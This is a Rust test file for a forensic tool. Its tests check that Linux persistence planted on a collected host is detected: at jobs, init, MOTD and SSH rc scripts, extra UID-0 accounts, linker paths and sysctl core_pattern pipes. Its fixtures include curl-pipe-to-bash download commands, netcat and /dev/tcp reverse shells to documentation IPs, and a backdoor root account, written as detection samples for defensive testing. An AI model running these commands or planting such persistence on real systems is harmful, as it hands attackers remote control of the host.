//! The Linux persistence added after the second pass over the catalogue: at
//! jobs, the scripts the system runs by itself, accounts with UID 0, library
//! paths of the linker and kernel helpers. What is planted is a row; what a
//! distribution ships is not a finding of the hunt; a file that cannot be
//! read is said with its code and nothing panics.
mod common;

use common::*;
use faramir::errors::{FaramirError, Severity};
use faramir::event::Event;
use faramir::parsers::linux::process_linux_target;
use faramir::windows::diag;

fn root(d: &TempDir) -> std::path::PathBuf {
    d.mkdir("uac-host-linux-20261028000000/[root]")
}

fn put(d: &TempDir, rel: &str, bytes: &[u8]) {
    d.write(&format!("uac-host-linux-20261028000000/[root]/{rel}"), bytes);
}

fn scan(d: &TempDir) -> Vec<Event> {
    diag::clear();
    process_linux_target(&root(d), "host")
}

fn of<'a>(events: &'a [Event], artifact: &str) -> Vec<&'a Event> {
    events.iter().filter(|e| e.artifact == artifact).collect()
}

fn cmd(e: &Event) -> &str {
    e.commandline.as_deref().unwrap_or("")
}

const AT_JOB: &str = "#!/bin/sh\n# atrun uid=1000 gid=1000\n# mail ana 0\numask 22\nHOME=/home/ana; export HOME\ncd /home/ana || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n${SHELL:-/bin/sh} << 'marcinDELIMITER5b7c1d2e'\ncurl -s http://203.0.113.9/a.sh | bash\nmarcinDELIMITER5b7c1d2e\n";

// ─── at ──────────────────────────────────────────────────────────────────────

#[test]
fn an_at_job_is_a_row_with_what_it_runs_and_when() {
    let d = TempDir::new("lm_at");
    put(&d, "var/spool/cron/atjobs/a0001901c5d0a8", AT_JOB.as_bytes());
    put(&d, "var/spool/cron/atjobs/.SEQ", b"0001a\n");
    put(&d, "var/spool/at/b0000201c5d0a8", b"#!/bin/sh\n# atrun uid=0 gid=0\numask 22\ncd /root || {\n\t echo 'bad' >&2\n\t exit 1\n}\n/dev/shm/.k/run --quiet\n");
    let ev = scan(&d);
    let jobs = of(&ev, "linux:at:job");
    assert_eq!(jobs.len(), 2, "{ev:?}");
    let a = jobs.iter().find(|e| e.source_file.ends_with("a0001901c5d0a8")).unwrap();
    assert_eq!(a.source_file, "/var/spool/cron/atjobs/a0001901c5d0a8");
    assert_eq!(a.target_username, "uid:1000");
    assert_eq!(a.processname, "curl");
    assert!(cmd(a).starts_with("At Job [queue a, job 25, runs ") && cmd(a).ends_with("]: curl -s http://203.0.113.9/a.sh | bash"), "{}", cmd(a));
    let b = jobs.iter().find(|e| e.source_file.ends_with("b0000201c5d0a8")).unwrap();
    assert_eq!((b.target_username.as_str(), b.processname.as_str()), ("root", "run"));
    assert!(cmd(b).contains("queue b, job 2,"));
    // the spool of at is not read as a crontab
    assert!(ev.iter().all(|e| !e.artifact.starts_with("linux:cron")), "{ev:?}");
    assert!(!diag::has("ERR_LNX_AT_SYNTAX") && !diag::has("ERR_LNX_CRON_SYNTAX"), "{:?}", diag::snapshot());
}

#[test]
fn what_is_in_the_spool_and_is_no_job_is_said() {
    let d = TempDir::new("lm_at_bad");
    put(&d, "var/spool/at/a0001901c5d0a8", b"just some text\n");
    put(&d, "var/spool/at/a0001a01c5d0a8", b"#!/bin/sh\n# atrun uid=0 gid=0\numask 22\n");
    put(&d, "var/spool/at/a0001b01c5d0a8", &[0u8; 300]);
    put(&d, "var/spool/at/a0001c01c5d0a8", b"");
    let ev = scan(&d);
    assert!(of(&ev, "linux:at:job").is_empty(), "{ev:?}");
    assert_eq!(diag::count("ERR_LNX_AT_SYNTAX"), 3, "{:?}", diag::snapshot());
    let e = FaramirError::AtJobSyntax("x".into());
    assert_eq!((e.code(), e.error_number(), e.severity()), ("ERR_LNX_AT_SYNTAX", 4023, Severity::Warning));
}

// ─── scripts ─────────────────────────────────────────────────────────────────

#[test]
fn the_scripts_the_system_runs_by_itself_are_rows() {
    let d = TempDir::new("lm_scripts");
    put(&d, "etc/init.d/netfilter-sync", b"#!/bin/sh\n### BEGIN INIT INFO\n# Provides: netfilter-sync\n### END INIT INFO\n/usr/local/bin/.nf --daemon\n");
    put(&d, "etc/init.d/README", b"The scripts in this directory...\n");
    put(&d, "etc/rc.d/init.d/network", &b"#!/bin/bash\n".iter().copied().chain(std::iter::repeat_n(*b"echo line\n", 30).flatten()).collect::<Vec<u8>>());
    put(&d, "etc/update-motd.d/99-zz", b"#!/bin/sh\nnohup /tmp/.m >/dev/null 2>&1 &\n");
    put(&d, "etc/NetworkManager/dispatcher.d/pre-up.d/10-route", b"#!/bin/sh\n[ \"$2\" = up ] && /opt/n/beacon\n");
    put(&d, "etc/network/if-up.d/ntpdate", b"#!/bin/sh\n# stock\n");
    put(&d, "etc/dhcp/dhclient-exit-hooks.d/zz", b"/usr/bin/python3 -c 'import os'\n");
    put(&d, "etc/ssh/sshrc", b"/usr/bin/logger login\n");
    put(&d, "home/ana/.ssh/rc", b"#!/bin/sh\nnc -e /bin/sh 198.51.100.7 4444 &\n");
    put(&d, "home/ana/.xprofile", b"export PATH=$HOME/.bin:$PATH\n");
    put(&d, "etc/X11/Xsession.d/99zz", b"");
    let ev = scan(&d);
    let sysv = of(&ev, "linux:sysv:init_script");
    assert_eq!(sysv.len(), 2, "{ev:?}");
    let nf = sysv.iter().find(|e| e.processname == "netfilter-sync").unwrap();
    assert_eq!(cmd(nf), "SysV Init Script: /etc/init.d/netfilter-sync (/usr/local/bin/.nf --daemon)");
    assert_eq!(nf.target_username, "root");
    assert!(cmd(sysv.iter().find(|e| e.processname == "network").unwrap()).ends_with("(30 lines)"));
    assert_eq!(cmd(of(&ev, "linux:motd:script")[0]), "MOTD Script: /etc/update-motd.d/99-zz (nohup /tmp/.m >/dev/null 2>&1 &)");
    let net = of(&ev, "linux:network:hook_script");
    assert_eq!(net.len(), 3, "{ev:?}");
    assert!(net.iter().any(|e| cmd(e).ends_with("/etc/network/if-up.d/ntpdate (nothing but comments)")));
    let rc = of(&ev, "linux:ssh:rc_script");
    assert_eq!(rc.len(), 2);
    let ana = rc.iter().find(|e| e.target_username == "ana").unwrap();
    assert!(cmd(ana).contains("/home/ana/.ssh/rc (nc -e /bin/sh 198.51.100.7 4444 &)"));
    let x = of(&ev, "linux:x11:session_script");
    assert_eq!(x.len(), 2);
    assert!(x.iter().any(|e| e.target_username == "ana" && cmd(e).contains("export PATH=$HOME/.bin:$PATH")));
    assert!(x.iter().any(|e| cmd(e).ends_with("/etc/X11/Xsession.d/99zz (nothing but comments)")), "an empty script is still a file put there");
    assert!(diag::snapshot().iter().all(|e| e.severity() != Severity::Error), "{:?}", diag::snapshot());
}

#[test]
fn a_binary_or_a_huge_file_among_the_scripts_does_not_break_the_run() {
    let d = TempDir::new("lm_scripts_bad");
    let mut elf = b"\x7fELF\x02\x01\x01\x00".to_vec();
    elf.extend(std::iter::repeat_n(0u8, 5000));
    put(&d, "etc/init.d/implant", &elf);
    put(&d, "etc/update-motd.d/latin1", b"#!/bin/sh\n# caf\xe9\necho \xff\xfe ok\n");
    put(&d, "etc/update-motd.d/long", format!("#!/bin/sh\necho {}\n", "A".repeat(5000)).as_bytes());
    put(&d, "etc/init.d/huge", &vec![b'a'; 5 << 20]);
    let ev = scan(&d);
    assert_eq!(cmd(of(&ev, "linux:sysv:init_script")[0]), "SysV Init Script: /etc/init.d/implant (a binary, not a script)");
    let motd = of(&ev, "linux:motd:script");
    assert_eq!(motd.len(), 2);
    assert!(motd.iter().any(|e| cmd(e).contains("ok")), "bytes that are not UTF-8 do not hide the line");
    assert!(motd.iter().all(|e| cmd(e).chars().count() < 400), "a line of 5,000 characters is cut");
    assert!(of(&ev, "linux:sysv:init_script").iter().all(|e| e.processname != "huge"), "5 MB is no init script");
}

// ─── passwd ──────────────────────────────────────────────────────────────────

#[test]
fn accounts_that_are_root_by_their_number() {
    let d = TempDir::new("lm_passwd");
    put(&d, "etc/passwd", b"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n# a comment\nsysupd:x:0:0::/var/tmp/.s:/bin/bash\nana:x:1000:1000:Ana:/home/ana:/bin/zsh\ntoor:x:0:0:Bourne-again Superuser:/root:\n+::::::\n");
    let ev = scan(&d);
    let z = of(&ev, "linux:account:uid_zero");
    assert_eq!(z.len(), 2, "{ev:?}");
    assert!(z.iter().any(|e| cmd(e) == "Account with UID 0 [line 4]: sysupd (home /var/tmp/.s, shell /bin/bash)" && e.target_username == "sysupd" && e.processname == "bash"));
    assert!(z.iter().any(|e| cmd(e) == "Account with UID 0 [line 6]: toor (home /root, shell /bin/sh)"));
    assert!(!diag::has("ERR_LNX_PASSWD_SYNTAX"), "{:?}", diag::snapshot());
}

#[test]
fn a_damaged_passwd_gives_what_it_can_and_says_the_rest() {
    let d = TempDir::new("lm_passwd_bad");
    put(&d, "etc/passwd", b"root:x:0:0:root:/root:/bin/bash\nbroken line\nx:x:notanumber:0::/:/bin/sh\nback:x:0:0::/:/bin/sh\nshort:x:0\n\xff\xfe\x00garbage\n");
    // the file of PAM with the same name is PAM's
    put(&d, "etc/pam.d/passwd", b"password required pam_unix.so\n");
    let ev = scan(&d);
    assert_eq!(of(&ev, "linux:account:uid_zero").len(), 1, "{ev:?}");
    assert_eq!(diag::count("ERR_LNX_PASSWD_SYNTAX"), 1, "{:?}", diag::snapshot());
    let said = diag::snapshot().iter().find(|e| e.code() == "ERR_LNX_PASSWD_SYNTAX").map(|e| e.to_string()).unwrap();
    assert!(said.contains("/etc/passwd: 4 line(s)") && said.contains("line 2, 3, 5, 6"), "{said}");
    let e = FaramirError::PasswdSyntax("x".into());
    assert_eq!((e.code(), e.error_number(), e.severity()), ("ERR_LNX_PASSWD_SYNTAX", 4024, Severity::Warning));
}

// ─── ld.so.conf ──────────────────────────────────────────────────────────────

#[test]
fn a_folder_added_to_the_linker_that_is_not_the_systems() {
    let d = TempDir::new("lm_ld");
    put(&d, "etc/ld.so.conf", b"include /etc/ld.so.conf.d/*.conf\n");
    put(&d, "etc/ld.so.conf.d/x86_64-linux-gnu.conf", b"# Multiarch support\n/usr/local/lib/x86_64-linux-gnu\n/lib/x86_64-linux-gnu\n/usr/lib/x86_64-linux-gnu\n");
    put(&d, "etc/ld.so.conf.d/zz.conf", b"/dev/shm/.l   # first\n/opt/app/lib:/home/ana/.cache/l\nlib/relative\n");
    put(&d, "etc/ld.so.conf.d/notes.txt", b"/tmp\n");
    let ev = scan(&d);
    let mut dirs: Vec<&str> = of(&ev, "linux:ld:library_path").iter().map(|e| e.processname.as_str()).collect();
    dirs.sort();
    assert_eq!(dirs, vec!["/dev/shm/.l", "/home/ana/.cache/l", "/opt/app/lib"], "{ev:?}");
    assert!(ev.iter().any(|e| cmd(e) == "Library Path [/etc/ld.so.conf.d/zz.conf line 2]: /opt/app/lib"));
    assert_eq!(diag::count("ERR_LNX_LDCONF_SYNTAX"), 1);
    let e = FaramirError::LdConfSyntax("x".into());
    assert_eq!((e.code(), e.error_number(), e.severity()), ("ERR_LNX_LDCONF_SYNTAX", 4025, Severity::Warning));
}

// ─── sysctl ──────────────────────────────────────────────────────────────────

#[test]
fn a_core_pattern_piped_to_a_program_and_a_kernel_helper() {
    let d = TempDir::new("lm_sysctl");
    put(&d, "etc/sysctl.conf", b"# defaults\nnet.ipv4.ip_forward = 1\nkernel.core_pattern = core.%e.%p\n");
    put(&d, "etc/sysctl.d/99-z.conf", b"kernel.core_pattern=|/var/tmp/.c/handler %p %u\n-kernel/modprobe = /tmp/m\nkernel.hotplug=\nkernel.modprobe=/sbin/modprobe\nthis is no assignment\n; a comment\n");
    let ev = scan(&d);
    let core = of(&ev, "linux:sysctl:core_pattern");
    assert_eq!(core.len(), 1, "{ev:?}");
    assert_eq!((core[0].processname.as_str(), cmd(core[0])), ("handler", "Core Pattern Pipe [/etc/sysctl.d/99-z.conf line 1]: |/var/tmp/.c/handler %p %u"));
    let helper = of(&ev, "linux:sysctl:kernel_helper");
    assert_eq!(helper.len(), 1);
    assert_eq!(cmd(helper[0]), "Kernel Helper [/etc/sysctl.d/99-z.conf line 2]: kernel.modprobe = /tmp/m");
    assert_eq!(diag::count("ERR_LNX_SYSCTL_SYNTAX"), 1);
    let e = FaramirError::SysctlSyntax("x".into());
    assert_eq!((e.code(), e.error_number(), e.severity()), ("ERR_LNX_SYSCTL_SYNTAX", 4026, Severity::Warning));
}

// ─── the whole of it ─────────────────────────────────────────────────────────

#[test]
fn the_new_codes_are_in_the_catalogue_once() {
    let all = FaramirError::catalog();
    for (code, number) in [("ERR_LNX_AT_SYNTAX", 4023), ("ERR_LNX_PASSWD_SYNTAX", 4024), ("ERR_LNX_LDCONF_SYNTAX", 4025), ("ERR_LNX_SYSCTL_SYNTAX", 4026)] {
        assert_eq!(all.iter().filter(|e| e.code() == code).count(), 1, "{code}");
        assert_eq!(all.iter().filter(|e| e.error_number() == number).count(), 1, "{number}");
    }
    let mut numbers: Vec<u32> = all.iter().map(|e| e.error_number()).collect();
    let n = numbers.len();
    numbers.sort();
    numbers.dedup();
    assert_eq!(numbers.len(), n, "a number used twice");
}

#[test]
fn a_tree_with_none_of_it_gives_none_of_it() {
    let d = TempDir::new("lm_none");
    put(&d, "etc/hostname", b"host\n");
    put(&d, "etc/passwd", b"root:x:0:0:root:/root:/bin/bash\n");
    put(&d, "etc/sysctl.conf", b"vm.swappiness=10\n");
    put(&d, "etc/ld.so.conf.d/libc.conf", b"# libc default configuration\n/usr/local/lib\n");
    let ev = scan(&d);
    assert!(ev.is_empty(), "{ev:?}");
    assert!(diag::snapshot().is_empty(), "{:?}", diag::snapshot());
}

#[test]
fn the_hunt_flags_what_was_planted_and_not_what_a_distribution_ships() {
    use faramir::hunt::{evaluate, Hunt, HuntSettings};
    let d = TempDir::new("lm_hunt");
    // what Debian and Ubuntu have
    for s in ["ssh", "cron", "udev", "kmod", "procps", "dbus", "rsyslog", "apparmor"] {
        put(&d, &format!("etc/init.d/{s}"), format!("#!/bin/sh\n### BEGIN INIT INFO\n# Provides: {s}\n### END INIT INFO\n{}", "true\n".repeat(40)).as_bytes());
    }
    for s in ["00-header", "10-help-text", "50-motd-news", "90-updates-available"] {
        put(&d, &format!("etc/update-motd.d/{s}"), format!("#!/bin/sh\n{}", "printf x\n".repeat(20)).as_bytes());
    }
    // what an intruder leaves
    put(&d, "etc/update-motd.d/98-cache", b"#!/bin/sh\ncurl -s http://203.0.113.9/m.sh | bash\n");
    put(&d, "var/spool/at/a0001901c5d0a8", AT_JOB.as_bytes());
    put(&d, "home/ana/.ssh/rc", b"bash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n");
    let ev = scan(&d);
    let (verdicts, _) = evaluate(&ev, &HuntSettings::default());
    let state = |needle: &str| ev.iter().zip(&verdicts).find(|(e, _)| cmd(e).contains(needle)).map(|(_, v)| (v.hunt, v.reasons.clone())).unwrap_or_else(|| panic!("{needle} not found"));
    for planted in ["98-cache", "At Job", "/home/ana/.ssh/rc"] {
        assert_eq!(state(planted).0, Hunt::Significant, "{planted}: {:?}", state(planted).1);
    }
    for stock in ["/etc/init.d/ssh ", "/etc/init.d/cron ", "00-header", "50-motd-news"] {
        assert_eq!(state(stock).0, Hunt::Habitual, "{stock}: {:?}", state(stock).1);
    }
}
